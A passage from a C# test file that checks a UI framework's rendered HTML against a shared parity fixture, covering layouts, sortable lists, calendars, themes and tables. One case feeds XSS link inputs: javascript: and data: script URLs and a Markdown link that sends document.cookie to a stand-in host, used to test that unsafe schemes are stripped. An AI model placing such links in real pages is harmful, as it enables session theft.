        ("merge-a-heading-that-holds-a-control", new MergeSemantics(Line(false, new MergeSemantics(Line(false, Body("Backup"),
            new Pressable(Body("Now"), () => { })), 2), Body("today"))), NoPresses),
        ("merge-a-button-whose-words-are-a-merge", new MergeSemantics(Line(false,
            new Pressable(new MergeSemantics(Body("Terms")), () => { }), Body("today"))), NoPresses),
        ("merge-a-merged-group-after-a-control", new MergeSemantics(Line(false, new Pressable(Body("Go"), () => { }),
            new MergeSemantics(new Group(Line(false, Body("Monthly"), Ticked()), "Plan")))), NoPresses),
        ("merge-a-checkbox-named-around-a-named-group", new MergeSemantics(Line(false, Ticked(), new LabelPart(Line(false,
            new MergeSemantics(Body("Backup")),
            new Group(Line(false, Body("Monthly"), new Pressable(Body("Change"), () => { })), "Plan"))))), NoPresses),
        ("merge-a-group-named-by-a-part-that-holds-a-merge", new MergeSemantics(Line(false, Body("Account"), new Group(Line(false,
            new LabelPart(Line(false, Body("Plan"), new MergeSemantics(Body("beta")), Line(false, Body("cloud"), new Box(new BoxStyle { Width = 8, Height = 8 })))),
            new Pressable(Body("Change"), () => { }))))), NoPresses),
        ("merge-a-consent-that-is-a-link", new MergeSemantics(Line(false, Ticked(), new LabelPart(new Text("", TypeRole.BodyM, Theme.TextPrimary,
            spans: [new TextRun("terms") { Destination = "/terms" }])), Body("today"))), NoPresses),
        ("merge-a-progress-whose-words-name-the-control", new MergeSemantics(Line(false, Ticked(),
            new Progress(new LabelPart(Body("Uploading"))), Body("now"))), NoPresses),
        ("merge-a-title", new MergeSemantics(Line(false, new MergeSemantics(Body("Backup"), 1), Body("today"))), NoPresses),
        // A LIST A POINTER SORTS (#1535): no element of its own, its column marked, and the reports the
        // browser's controller dispatches declared by the server. Its words (#1564) are attributes both sides
        // write, escaped alike.
        ("sortable-column", new Sortable(Stack(0, new SortableItem(new Text("a", TypeRole.BodyM, Theme.TextPrimary), "a"),
            new SortableItem(new Text("b", TypeRole.BodyM, Theme.TextPrimary), "b")), "todo", _ => { },
            new SortAnnouncements("Pressione Espaço & solte \"já\".", "Took {0}.", "{0} now {1}/{2} in {3}.", "{0} in {1}.",
                "Not there.", "Left {0} at {1}.", "Left {0} in {1}.", "Back <{0}>."),
            group: "board",
            onHovered: _ => { }), NoPresses),
        // A list with a look of its own (#1602): each member it sets on its element, for the controller to lay over
        // the browser's theme.
        ("sortable-styled", new Sortable(Stack(0, new SortableItem(new Text("a", TypeRole.BodyM, Theme.TextPrimary), "a")),
            "todo", _ => { }, style: new SortableTheme { LiftedOpacity = 0.25f, CopyElevation = 5, MaxLean = 0 }), NoPresses),
        ("accordion-switches", new Accordion([
            new AccordionItem("One") { Content = new Text("body one", TypeRole.BodyM, Theme.TextPrimary) },
            new AccordionItem("Two") { Content = new Text("body two", TypeRole.BodyM, Theme.TextPrimary) },
        ], 0), [1]),
        // A TREE (#1529, #1530): a role="tree" host whose items are div treeitems with their level and
        // place, not wrapped in rows. The first press opens the folder and the second presses the item
        // it showed, so the frames pin the open state and the keyboard's item moving with a press.
        ("tree-opens", new TreeView([
            new TreeNode("src", "src")
            {
                Children = [new TreeNode("src/App.cs", "App.cs") { IsLeaf = true }, new TreeNode("src/Ui.cs", "Ui.cs") { IsLeaf = true }],
            },
            new TreeNode("README.md", "README.md") { IsLeaf = true },
        ], "src/Ui.cs", label: "Files"), [0, 1]),
        // A tree that moves its nodes (#1533): a nesting sortable around the composite, and each node row an item,
        // marked the same on both sides (the list's id, axis and nesting, each row's id), and keyed by its node.
        ("tree-moves", new TreeView([
            new TreeNode("src", "src")
            {
                Children = [new TreeNode("src/App.cs", "App.cs") { IsLeaf = true }],
            },
            new TreeNode("README.md", "README.md") { IsLeaf = true },
        ], label: "Files", expandedKeys: ["src"], onMoved: _ => Task.CompletedTask), NoPresses),

        // A COMPOSITE, and the first case here whose tree is a grid: 31 cells, seven column
        // headers, a roving tab order, and a selection stated as an attribute. Pinned under a
        // fixed culture and a fixed date, or the fixture would say something different every day.
        ("calendar-july-2026", new eQuantic.UI.Components.Calendar(new DateOnly(2026, 7, 17)), NoPresses),
        ("calendar-bounded", new eQuantic.UI.Components.Calendar(new DateOnly(2026, 7, 17),
            min: new DateOnly(2026, 7, 10), max: new DateOnly(2026, 7, 20)), NoPresses),
        // DRIVEN: pressing a day is the whole point of a calendar, and the frame after it is where
        // a twin whose state moved differently shows. Index 2 is the first day CELL — the two
        // chevrons come first in tree order — so this picks July 1st over the 17th.
        ("calendar-picks-a-day", new eQuantic.UI.Components.Calendar(new DateOnly(2026, 7, 17)), [2]),

        // LINKS AND THEIR SCHEMES (#1286): a Link, a run that links and a Markdown link carry a destination
        // whose scheme an href may carry, and write none for any other, folded as a browser folds it.
        ("links-with-schemes", Stack(Space.S2,
            new Link("javascript:alert(1)", new Text("script", TypeRole.BodyM, Theme.TextPrimary)),
            new Link(" JaVa\tScRiPt:alert(1)", new Text("folded", TypeRole.BodyM, Theme.TextPrimary)),
            new Link("mailto:team@example.com", new Text("mail", TypeRole.BodyM, Theme.TextPrimary)),
            new Text("", TypeRole.BodyM, Theme.TextPrimary,
                spans: [
                    new TextRun("data") { Destination = "data:text/html,<script>alert(1)</script>" },
                    new TextRun("vb") { Destination = "VBSCRIPT:msgbox" },
                    new TextRun("call") { Destination = "tel:+351210000000" },
                    new TextRun("web") { Destination = "HTTPS://example.com" },
                    new TextRun("here") { Destination = "#top" },
                    new TextRun("next") { Destination = "docs/next?page=2" },
                ]),
            new Markdown("[click](javascript:location='//evil.example/?'+document.cookie) and [docs](https://example.com/docs)")),
            NoPresses),

        // LINKS UNDER A LANGUAGE (LinkLanguages): a Link and a run that links each carry the active
        // language on an app-internal href and warm it on hover, and leave somebody else's alone,
        // a protocol-relative one included. The run took its destination as written (#505).
        ("links-in-portuguese", Stack(Space.S2,
            new Link("/", new Text("home", TypeRole.BodyM, Theme.TextPrimary)),
            new Link("//cdn.example.com/x", new Text("cdn", TypeRole.BodyM, Theme.TextPrimary)),
            new Text("", TypeRole.BodyM, Theme.TextPrimary,
                spans: [
                    new TextRun("Read the "),
                    new TextRun("terms") { Destination = "/terms" },
                    new TextRun(", the "),
                    new TextRun("docs") { Destination = "https://example.com/docs" },
                    new TextRun(" and the "),
                    new TextRun("cdn") { Destination = "//cdn.example.com/x" },
                ])), NoPresses),

        // A ZERO WEIGHT (#680): the server raised it to 1 while the twin wrote the zero, so the two
        // disagreed about whether the item grows. At a basis it keeps the basis; without one it
        // starts from its content, which is a declaration of its own on each side.
        ("flexible-zero-weight-at-a-basis", Line(wrap: true,
            new Flexible(new Text("picture", TypeRole.BodyM, Theme.TextPrimary), flex: 0, basis: 540),
            new Flexible(new Text("story", TypeRole.BodyM, Theme.TextPrimary), flex: 1, basis: 380)), NoPresses),
        ("flexible-zero-weight-from-content", Line(wrap: false,
            new Flexible(new Text("label", TypeRole.BodyM, Theme.TextPrimary), flex: 0),
            new Flexible(new Text("rest", TypeRole.BodyM, Theme.TextPrimary), flex: 1)), NoPresses),
        // A FRACTIONAL basis (#692): the server wrote it through TokenCss.Px, two decimals at most,
        // and the twin wrote it raw, so 540.125 and the float 540.12 each hydrated as another class.
        ("flexible-fractional-basis", Line(wrap: true,
            new Flexible(new Text("half", TypeRole.BodyM, Theme.TextPrimary), flex: 1, basis: 540.125f),
            new Flexible(new Text("float", TypeRole.BodyM, Theme.TextPrimary), flex: 1, basis: 540.12f)), NoPresses),
        // A zero weight's SHRINK FACTOR: the declarations Chrome lays out at 480 and 520 in a row of
        // 1000, the numbers FlexZeroWeightLayoutTests holds Photon to.
        ("flexible-zero-weight-shrink-factor", Line(wrap: false,
            new Flexible(new Text("three", TypeRole.BodyM, Theme.TextPrimary), flex: 0, basis: 540, shrink: 3),
            new Flexible(new Text("one", TypeRole.BodyM, Theme.TextPrimary), flex: 0, basis: 540, shrink: 1)), NoPresses),

        // AN ADAPTIVE NODE'S ARMS (#669, #670, #671), the issues' own trees. Fractional thresholds
        // name their gates with an underscore, and past a thousand dp the two producers spelled one
        // differently; a Gap arm lowers on its column's axis; a Positioned arm is anchored in its
        // stack. Hydration adopts the server's gates and arms by these classes.
        ("adaptive-fractional-thresholds", Stack(0, new AdaptiveNode(
            new Text("narrow", TypeRole.BodyM, Theme.TextPrimary),
            new Text("middle", TypeRole.BodyM, Theme.TextPrimary),
            new Text("wide", TypeRole.BodyM, Theme.TextPrimary))
        {
            MediumFrom = 703.7037f,
            ExpandedFrom = 1066.6667f,
        }), NoPresses),
        ("adaptive-gaps-in-column", Stack(0,
            new Text("above", TypeRole.BodyM, Theme.TextPrimary),
            new AdaptiveNode(Spacer.Fixed(24), null, Spacer.Fixed(64)) { ExpandedFrom = 980 },
            new Text("below", TypeRole.BodyM, Theme.TextPrimary)), NoPresses),
        ("adaptive-positioned-in-stack", AdaptiveCorner(), NoPresses),
        ("fields-in-the-corners-of-a-stack", FieldsInCorners(), NoPresses),
        // A drawing whose shapes are inputs (#674): two concelhos, one picked and with a hover in every
        // member a path has, beside a line that stays a picture. Hydration adopts each path by its
        // role, its state and its classes, the hover's among them.
        ("drawing-with-input-shapes", new Drawing(new VectorDrawing(0, 0, 100, 100,
        [
            new VectorShape("M0 0 L100 0 L0 100 Z", VectorPaint.Solid(new Color(17, 24, 39, 255)))
            {
                Label = "Porto",
                OnPressed = () => { },
                Selected = true,
                Hover = new StyleDiff
                {
                    Background = Theme.SurfaceSubtle, Border = new Border(2, Theme.Border), Opacity = 0.9f,
                },
            },
            new VectorShape("M100 0 L100 100 L0 100 Z", VectorPaint.Inherit) { Label = "Matosinhos", OnPressed = () => { } },
            new VectorShape("M0 0 L100 100", VectorPaint.None, VectorPaint.Inherit, 1),
        ]), 200), NoPresses),
    ];

    /// <summary>
    /// The language a case's links are lowered in, by case name, as an app with language prefixes
    /// serves a page in Portuguese. The twin declares the same table, so a case lowered in another
    /// language on one side shows as a different href.
    /// </summary>
    private static readonly Dictionary<string, string> LinkLanguages = new()
    {
        ["links-in-portuguese"] = "pt-BR",
    };

    /// <summary>A component that is only lowered, never driven.</summary>
    private static readonly int[] NoPresses = [];

    /// <summary>The card of the hover-lift cases: every shadow part, a pattern layer and a resting
    /// transform at its base, and a hover and a focus that change each of them.</summary>
    /// <summary>A collapsing header over two boxes: one that names every member a collapsed look can, over a resting
    /// look of its own and a transition that must leave the named members out, and a fill with a hover.</summary>
    private static VisualNode CollapsedBoxes(bool simulated)
    {
        VisualNode header = new Pinned(Stack(0,
            new Box(new BoxStyle
            {
                Width = 96, Height = 96, Opacity = 0.8f, Background = Theme.Surface,
                Transition = new TransitionSpec(StyleChannels.Colors | StyleChannels.Opacity | StyleChannels.Transform),
                Shadows = [new ShadowSpec(0, 2, 4, 0, Theme.Border)],
                Border = new Border(1, Theme.Border),
                Scrolled = new StyleDiff { Opacity = 0.3f },
                Collapsed = new StyleDiff
                {
                    Opacity = 0, Background = Theme.SurfaceSubtle, Foreground = Theme.TextPrimary,
                    Border = new Border(1, Theme.FocusRing), BackdropBlur = 12,
                    Transform = Transform2D.Translate(0, -8) with { RotationDegrees = 90, ScaleX = 0.5f, ScaleY = 0.5f },
                    Shadows = [new ShadowSpec(0, 4, 8, 0, Theme.FocusRing), new ShadowSpec(0, 1, 2, 3, Theme.Border)],
                },
            }),
            new Box(new BoxStyle
            {
                Width = 80, Height = 32, Background = Theme.SurfaceSubtle,
                Collapsed = new StyleDiff { Background = Theme.Surface, Elevation = 2 },
                Hover = new StyleDiff { Background = Theme.SurfaceHighlight },
            }))) { CollapseExtent = 144 };
        return simulated ? new Simulated(SimulatedState.Hovered, header) : header;
    }

    private static Box HoverLift() => new(new BoxStyle
    {
        Width = 40,
        Height = 40,
        Background = Brush.Layered(Theme.Surface, new GridPattern(16, Theme.Border)),
        Elevation = 1,
        Shadows =
        [
            new ShadowSpec(-6, 0, 24, 0, Theme.FocusRing), new ShadowSpec(0, 2, 4, 0, Theme.Border),
            new ShadowSpec(0, 0, 0, 0, Theme.Border), new ShadowSpec(0, 1, 0, 0, Theme.SurfaceSubtle) { Inner = true },
        ],
        Transform = Transform2D.Rotate(2),
        Hover = new StyleDiff
        {
            Elevation = 3,
            Shadows = [new ShadowSpec(0, 4, 32, 2, Theme.FocusRing)],
            Transform = Transform2D.Translate(0, -2),
            Background = Brush.Layered(Theme.Surface, new GridPattern(16, Theme.Border),
                Brush.Linear(GradientDirection.ToRight, Theme.SurfaceSubtle, Theme.Surface)),
            BackdropBlur = 8,
            Opacity = 0.9f,
        },
        Focus = new StyleDiff { Elevation = 0, Transform = Transform2D.Scale(1) },
    });

    /// <summary>The tile of the pattern cases: a solid shape, an inherited one at 55% and a two-stop run.</summary>
    private static readonly VectorDrawing TileArt = new(0, 0, 24, 16,
    [
        new VectorShape("M0 0H12V8H0Z", VectorPaint.Solid(Color.FromRgb(0xC8, 0x79, 0x6B))),
        new VectorShape("M12 0H24V8H12Z", new VectorPaint(VectorPaintKind.Inherit, Color.Black.WithOpacity(0.55f))),
        new VectorShape("M0 8H24V16H0Z", VectorPaint.Gradients(VectorPaintKind.LinearGradient,
            new VectorGradient(0, 0, 1, 0, 0, false,
                [new VectorStop(0, Color.FromRgb(255, 0, 0)), new VectorStop(1, Color.FromRgb(0, 0, 255))]))),
    ]);

    private static Box BoxPatterns() => new(new BoxStyle
    {
        Width = 320,
        Height = 200,
        Border = new Border(2, Theme.Border),
        Background = Brush.Layered(
            new GridPattern(24, Theme.Border, 2) { Area = BoxArea.Border, ClipTo = BoxArea.Padding, Attachment = TileAttachment.Window },
            new DrawingPattern(TileArt, TileLength.Fraction(0.25f), 40, new ColorToken(Color.FromRgb(0x33, 0x44, 0x55)))
            {
                HorizontalRepeat = TileRepeat.Once,
                VerticalRepeat = TileRepeat.Spaced,
                Anchor = new Point(0.5f, 1),
                Offset = new Point(12, -8),
                Area = BoxArea.Content,
                ClipTo = BoxArea.Padding,
                Attachment = TileAttachment.Window,
                Opacity = 0.5f,
            },
            new ImagePattern("img/a\"b.png")
            {
                Fit = ImageFit.Cover,
                HorizontalRepeat = TileRepeat.Fitted,
                Anchor = new Point(1, 0),
                Area = BoxArea.Border,
                ClipTo = BoxArea.Content,
            },
            Brush.Radial(new Point(0.5f, 0.5f), RadialExtent.Dp(200, 120), Theme.Colors(Variant.Info).Base, new ColorToken(Color.Transparent)),
            Brush.Linear(GradientDirection.ToRight, Theme.Scrim, new ColorToken(Color.Transparent))),
    });

    private static Box BoxPatternThemed() => new(new BoxStyle
    {
        Width = 320,
        Height = 200,
        Background = Brush.Layered(
            new DrawingPattern(TileArt, 48),
            new DrawingPattern(TileArt, 48, tint: Theme.TextMuted),
            new ImagePattern("img/linen.png", 120) { DarkSource = "img/linen-dark.png" }),
    });

    /// <summary>The stack of the directionality cases: a box with more padding at its start and a border at its
    /// start, a box padded alike on both sides, and a child positioned at the start.</summary>
    private static Primitives.Stack StartAndEnd()
    {
        var stack = new Primitives.Stack();
        stack.Add(new Box(new BoxStyle
        {
            Width = 200, Height = 100, Padding = new EdgeInsets(24, 8, 8, 4),
            Border = Border.Only(BorderSides.Start, 2, Theme.Border),
        }, new Box(new BoxStyle { Width = 40, Height = 40, Padding = new EdgeInsets(8, 4, 8, 4) })));
        stack.Add(new Positioned(new Text("start", TypeRole.BodyM, Theme.TextPrimary), top: 8, start: 16));
        return stack;
    }

    /// <summary>The stack of the shifted-centre case: a child at half the stack's width, moved back half its own.</summary>
    private static Primitives.Stack ShiftedCentre()
    {
        var stack = new Primitives.Stack();
        stack.Add(new Box(new BoxStyle { Width = 200, Height = 100 }));
        stack.Add(new Positioned(new Text("centre", TypeRole.BodyM, Theme.TextPrimary), top: 8)
        {
            StartFraction = 0.5f,
            ShiftX = -0.5f,
        });
        return stack;
    }

    /// <summary>The card of the pressable-through-wrappers case.</summary>
    private static Box LiftCard() => new(new BoxStyle { Width = 40, Height = 40, Background = Theme.Surface });

    private static Primitives.Stack MeasuredLayer()
    {
        var stack = new Primitives.Stack();
        stack.Add(LiftCard());
        stack.Add(new Measured(new Box(), _ => { }));
        return stack;
    }

    /// <summary>The stack of #671: a slab, and an AdaptiveNode whose wide arm is a Positioned in the
    /// slab's top end corner.</summary>
    private static Primitives.Stack AdaptiveCorner()
    {
        var stack = new Primitives.Stack();
        stack.Add(new Box(new BoxStyle { Width = 400, Height = 300, Background = Theme.Surface }));
        stack.Add(new AdaptiveNode(new Box(), null,
            new Positioned(new Text("corner", TypeRole.BodyM, Theme.TextPrimary), top: 0, end: 0))
        {
            ExpandedFrom = 980,
        });
        return stack;
    }

    /// <summary>A bare field and one with a Focus around it, each in a corner of a stack taller than both (#1900).</summary>
    private static Primitives.Stack FieldsInCorners()
    {
        var stack = new Primitives.Stack();
        stack.Add(new Box(new BoxStyle { Width = 300, Height = 400 }));
        stack.Add(new Positioned(new TextEntry("", null, "Bare"), top: 8, start: 8));
        stack.Add(new Positioned(new Focus(new TextEntry("", null, "Focused")), top: 80, start: 8));
        return stack;
    }

    /// <summary>The control of the control-states cases: a raised surface with a hover, a focus and a
    /// press, each changing what the others do not, and the pressed fill it has always had, in its
    /// own Pressed diff since #616.</summary>
    private static Pressable ControlStates() => new(new Box(new BoxStyle
    {
        Width = 40,
        Height = 40,
        Background = Theme.Surface,
        Elevation = 2,
        Hover = new StyleDiff { Elevation = 3 },
        Focus = new StyleDiff { Border = new Border(2, Theme.FocusRing), Opacity = 0.95f },
        Pressed = new StyleDiff
        {
            Transform = Transform2D.Scale(0.985f), Elevation = 1, Background = Theme.SurfaceSubtle,
        },
    }), () => { });

    private static Pressable NestedControlStates() => new(new Box(new BoxStyle
    {
        Width = 80,
        Height = 48,
        Background = Theme.Surface,
        Focus = new StyleDiff { Opacity = 0.9f },
        Pressed = new StyleDiff { Background = Theme.SurfaceSubtle },
    }, ControlStates()), () => { });

    private static Pressable DisabledControlStates() =>
        new(ControlStates().Child, () => { }, disabled: true);

    private static eQuantic.UI.Spreadsheets.Spreadsheet Sheet()
    {
        var sheet = new eQuantic.UI.Sheet.SheetController(rows: 30, cols: 6);
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(0, 0), "Ledger");
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(1, 1), "42");
        sheet.Selection = new eQuantic.UI.Sheet.SheetRange(new eQuantic.UI.Sheet.CellRef(1, 1),
            new eQuantic.UI.Sheet.CellRef(2, 2));
        return new eQuantic.UI.Spreadsheets.Spreadsheet(sheet, width: SizeValue.Fill, height: SizeValue.Fixed(240));
    }

    /// <summary>A sheet whose B2 is being edited from its value, with part of the entry selected: the cell's
    /// editor draws the entry, the band under the selection and the caret.</summary>
    /// <summary>A sheet whose name box was given the keyboard, B0 typed into it and Enter pressed: a Go To that
    /// names nothing, so the box keeps B0 and is invalid.</summary>
    private static eQuantic.UI.Sheet.SheetController NamedNothing()
    {
        var sheet = new eQuantic.UI.Sheet.SheetController(rows: 30, cols: 6);
        var box = (eQuantic.UI.Primitives.ICodeSurfaceModel)sheet.NameBox;
        TestKeyboard.On(sheet.NameBox.FocusNode);
        box.HandleText("B0");
        box.HandleKey("Enter", KeyModifiers.None, eQuantic.UI.Primitives.KeyboardConvention.Standard, null);
        return sheet;
    }

    private static eQuantic.UI.Sheet.SheetController Editing()
    {
        var sheet = new eQuantic.UI.Sheet.SheetController(rows: 30, cols: 6);
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(1, 1), "Budget");
        sheet.Selection = new eQuantic.UI.Sheet.SheetRange(new eQuantic.UI.Sheet.CellRef(1, 1));
        sheet.BeginEdit("Budget", eQuantic.UI.Sheet.SheetEditMode.Edit);
        sheet.Entry.Selection = new eQuantic.UI.Code.CodeRange(new eQuantic.UI.Code.CodePosition(0, 2),
            new eQuantic.UI.Code.CodePosition(0, 5));
        return sheet;
    }

    /// <summary>A sheet whose B2:B4 holds two numbers and a word, selected, in add mode: the status bar
    /// says add mode is on, and writes the average, the count and the sum.</summary>
    private static eQuantic.UI.Sheet.SheetController Summing(string first = "7.01", string second = "14.02",
        string third = "text")
    {
        var sheet = new eQuantic.UI.Sheet.SheetController(rows: 30, cols: 6);
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(1, 1), first);
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(2, 1), second);
        sheet.Document.SetCell(new eQuantic.UI.Sheet.CellRef(3, 1), third);
        sheet.Selection = new eQuantic.UI.Sheet.SheetRange(new eQuantic.UI.Sheet.CellRef(1, 1),
            new eQuantic.UI.Sheet.CellRef(3, 1));
        ((eQuantic.UI.Primitives.ISheetSurfaceModel)sheet).HandleKey("F8", KeyModifiers.Shift,
            eQuantic.UI.Primitives.KeyboardConvention.Standard, null);
        return sheet;
    }

    private static TableView TableAs(TableRole role) => new(new UniformTableSpans(6, 28), new UniformTableSpans(4, 96),
        (row, column) => row == 4 && column == 3 ? null : new Text($"{row}:{column}", TypeRole.Caption, Theme.TextPrimary),
        pinnedRows: 1,
        pinnedColumns: 1,
        label: "ledger",
        role: role,
        cellRole: (row, column) => row == 0 ? TableCellRole.ColumnHeader
            : column == 0 ? TableCellRole.RowHeader
            : TableCellRole.Cell,
        selected: (row, column) => column == 2 && row >= 2 && row <= 3,
        current: new TableRange(3, 2));

    /// <summary>A table view with no label and no role, a group: the likely case, since both are optional, whose
    /// reading order owns its cells as a table's rows do (#1331, #1426).</summary>
    private static TableView UnlabelledGroup() => new(new UniformTableSpans(3, 28), new UniformTableSpans(2, 96),
        (row, column) => new Text($"{row}:{column}", TypeRole.Caption, Theme.TextPrimary));

    /// <summary>A table with no label, which a reader still reads as rows of cells.</summary>
    private static TableView Unlabelled() => new(new UniformTableSpans(3, 28), new UniformTableSpans(2, 96),
        (row, column) => new Text($"{row}:{column}", TypeRole.Caption, Theme.TextPrimary),
        role: TableRole.Table);

    private static TableView TableGrid() => new(new UniformTableSpans(6, 28), new UniformTableSpans(4, 96),
        (row, column) => new Text($"{row}:{column}", TypeRole.Caption, Theme.TextPrimary),
        pinnedRows: 1,
        pinnedColumns: 1,
        label: "grid",
        marks: [new TableViewCell(0, 0, new Box(new BoxStyle { Border = new Border(2, Theme.FocusRing) }),
            mark: true, rows: 2, columns: 2)]);

    /// <summary>
    /// The bridges under parity (review of #2315), each a <see cref="VisualNodeComponent"/> in a theme of its own: one
    /// whose code face differs from the document's carries the scope on its root, a styled list inside one is scoped
    /// once, and one whose faces are the document's writes nothing. The twin renders its own bridge in the same theme.
    /// </summary>
    private static IEnumerable<(string Name, VisualNode Node, IAppTheme? Theme, IAppTheme? Document)> BridgeCases() =>
    [
        ("bridge-faces-differ", FacedLines(), new SubtreeFacesTheme(Theme, text: null, SubtreeFacesTheme.VictorMono), null),
        ("bridge-faces-equal", FacedLines(), new SubtreeFacesTheme(Theme, text: null, mono: null), null),
        // A bridge on another grid than the document's carries the space scope on its root (#2448).
        ("bridge-spacing-differ", FacedLines(), Theme.With(spacing: SpaceScale.OnGrid(6)), null),
        ("bridge-spacing-equal", FacedLines(), Theme.With(spacing: SpaceScale.OnGrid(4)), null),
        // And one of other colours the colour scope (#2310).
        ("bridge-colours-differ", ColouredLines(), BrandColours, null),
        ("bridge-styled-list", new List([new ListItem("Inbox")], style: new ListTheme { ItemHeight = 61 }),
            new SubtreeFacesTheme(Theme, text: null, SubtreeFacesTheme.VictorMono), null),
        // A bridge with no theme of its own, in a document whose text face is not Photon's, holding a section with
        // the document's faces: both producers draw the bridge in the document's theme, and the section writes nothing.
        ("bridge-themeless-in-a-faced-document", new Primitives.Theme(FacedDocument, FacedLines()), null, FacedDocument),
    ];

    /// <summary>A document whose text face is its own: Photon's theme with "Atkinson Hyperlegible Next".</summary>
    private static readonly IAppTheme FacedDocument =
        new SubtreeFacesTheme(Theme, new FontFamily("Atkinson Hyperlegible Next"), mono: null);

    /// <summary><paramref name="node"/> drawn by a bridge in <paramref name="theme"/>, or in none of its own, in a render
    /// whose document is <paramref name="document"/>'s, or <see cref="Theme"/>'s, atomized as the server writes it.</summary>
    private static HtmlNode Bridged(VisualNode node, IAppTheme? theme, IAppTheme? document)
    {
        using (RenderChannels.BridgeWith(new RenderChannels(document ?? Theme)))
            return new VisualNodeComponent(node, theme).Render();
    }

    private static readonly Space S4 = new(SpaceStep.S4, 1);
    private static readonly Space TwiceS2 = 2 * new Space(SpaceStep.S2, 1);

    private static VisualNode OnSix(VisualNode section) => new Primitives.Theme(Theme.With(spacing: SpaceScale.OnGrid(6)), section);

    private static VisualNode Leaf() => new Box(new BoxStyle { Width = 40, Height = 40 });

    private static Grid Cells(Grid grid, params VisualNode[] children)
    {
        foreach (var child in children) grid.Add(child);
        return grid;
    }

    private static VisualNode Outline(string id) =>
        new Sortable(Stack(0, new SortableItem(Leaf(), "a", depth: 1)), id, _ => { }, indent: S4);

    /// <summary>The section the colour cases place: Photon's theme with an ink that is the page's background and a background of
    /// its own (TS twin: <c>brandColours</c>).</summary>
    private static readonly IAppTheme BrandColours = RecolouredTheme.Of(Theme,
        (nameof(IAppTheme.TextPrimary), Theme.Background), (nameof(IAppTheme.Background), Theme.LinkColor));

    /// <summary>One that states what Photon's leaves unsaid too, its scrollbars and the text a selection covers.</summary>
    private static readonly IAppTheme StatedColours = RecolouredTheme.Of(Theme,
        (nameof(IAppTheme.TextPrimary), Theme.LinkColor), (nameof(IAppTheme.OnSelection), Theme.TextInverse),
        (nameof(IAppTheme.ScrollbarThumb), Theme.LinkColor));

    /// <summary>What a section's colours reach: a text that names none, a fill that is the page's background, and a field.</summary>
    private static VisualNode ColouredLines() => Stack(Space.S2, new Text("Pricing"),
        new Box(new BoxStyle { Background = Theme.Background }, new Text("literal")), new TextEntry("typed", null, "Field"));

    /// <summary>The text and the code of the face cases: a column of a paragraph and a line of code.</summary>
    private static VisualNode FacedLines() => Stack(Space.S2, new Text("Pricing", TypeRole.BodyM, Theme.TextPrimary),
        new Text("let x = 1;", TypeRole.BodyM, Theme.TextPrimary, mono: true));

    private static VisualNode Stack(float gap, params VisualNode[] children)
    {
        var column = new Column(gap);
        foreach (var child in children) column.Add(child);
        return column;
    }

    private static Text Body(string words) => new(words, TypeRole.BodyM, Theme.TextPrimary);

    private static Pressable Ticked() => new(Line(false), () => { }, selected: true, role: PressableRole.Checkbox);

    private static VisualNode Setting() =>
        Line(false, new LabelPart(Body("Wi-Fi")), new DescriptionPart(Body("Connects by itself")), Ticked());

    private static VisualNode Cells(params VisualNode[] cells) =>
        new TableView(new UniformTableSpans(cells.Length, 40), new UniformTableSpans(1, 300), (row, _) => cells[row],
            width: SizeValue.Fixed(400), height: SizeValue.Fixed(200), role: TableRole.Table);

    /// <summary>A container a part inside it names, beside words of its own.</summary>
    private static VisualNode NamedByItsPart(Func<VisualNode, VisualNode> container) => Line(false,
        container(Stack(8, new LabelPart(new Text("Plan", TypeRole.Label, Theme.TextPrimary)),
            new Text("Monthly", TypeRole.BodyM, Theme.TextPrimary))),
        new Text("Billing", TypeRole.BodyM, Theme.TextPrimary));

    private static Row Filling(VisualNode child)
    {
        var row = new Row(gap: 0) { Width = SizeValue.Fill, Height = SizeValue.Fill };
        row.Add(child);
        return row;
    }

    private static VisualNode Line(bool wrap, params VisualNode[] children)
    {
        var row = new Row(gap: 0) { Wrap = wrap };
        foreach (var child in children) row.Add(child);
        return row;
    }

    private static Stack Stacked(params VisualNode[] layers)
    {
        var stack = new Stack();
        foreach (var layer in layers) stack.Add(layer);
        return stack;
    }

    /// <summary>The children in the wrappers a custom layout writes: the server never runs its delegate.</summary>
    private static CustomMultiChildLayout Placed(params LayoutId[] children)
    {
        var layout = new CustomMultiChildLayout(new Unplaced());
        foreach (var child in children) layout.Add(child);
        return layout;
    }

    private sealed class Unplaced : MultiChildLayoutDelegate;

    /// <summary>A component of no key that builds <paramref name="root"/>, which may carry one.</summary>
    private sealed class Building(VisualNode root) : StatelessComponent
    {
        public override VisualNode Build(ComponentContext context) => root;
    }

    /// <summary>A row of one cell, under <paramref name="key"/>.</summary>
    private static Row GridRow(string? key, string cell)
    {
        var row = new Row(gap: 0) { Key = key };
        row.Add(new Pressable(new Text(cell, TypeRole.BodyM, Theme.TextPrimary), () => { }, cell, role: PressableRole.GridCell));
        return row;
    }

    [Fact]
    public void TheLoweredTrees_MatchTheSharedFixture()
    {
        var json = new JsonObject();
        // A FIXED culture for the whole set: a calendar reads CultureInfo for its day and month
        // names, so a fixture generated in São Paulo would differ from one generated in Berlin.
        // The UI culture too, and for a different reason: a component's own labels come from
        // SdkStrings through a ResourceManager, which reads THAT one. The twin installs the same
        // pair before replaying.
        var previousCulture = CultureInfo.CurrentCulture;
        var previousUiCulture = CultureInfo.CurrentUICulture;
        CultureInfo.CurrentCulture = new CultureInfo("en-US");
        CultureInfo.CurrentUICulture = new CultureInfo("en-US");
        try
        {
            foreach (var (name, node, presses) in Cases())
            {
                Func<string, string>? linkPolicy = LinkLanguages.TryGetValue(name, out var language)
                    ? path => path == "/" ? $"/{language}" : $"/{language}{path}"
                    : null;
                json[name] = JsonValue.List(Frames(node, presses, linkPolicy).Select(Canonical));
            }
            // A bridge drawn in a theme of its own, in a render whose document is Photon's (#2300, review of #2315).
            foreach (var (name, node, theme, document) in BridgeCases())
                json[name] = JsonValue.List([Canonical(Bridged(node, theme, document))]);
        }
        finally
        {
            CultureInfo.CurrentCulture = previousCulture;
            CultureInfo.CurrentUICulture = previousUiCulture;
        }

        var text = json.ToJson();
        var path = FixturePath();
        if (Environment.GetEnvironmentVariable("EQ_UPDATE_PARITY_FIXTURE") == "1")
        {
            File.WriteAllText(path, text);
            return;
        }

        File.ReadAllText(path).Replace("\r\n", "\n").Should().Be(text.Replace("\r\n", "\n"),
            "the lowered tree of every component must be the one the twin produces — regenerate "
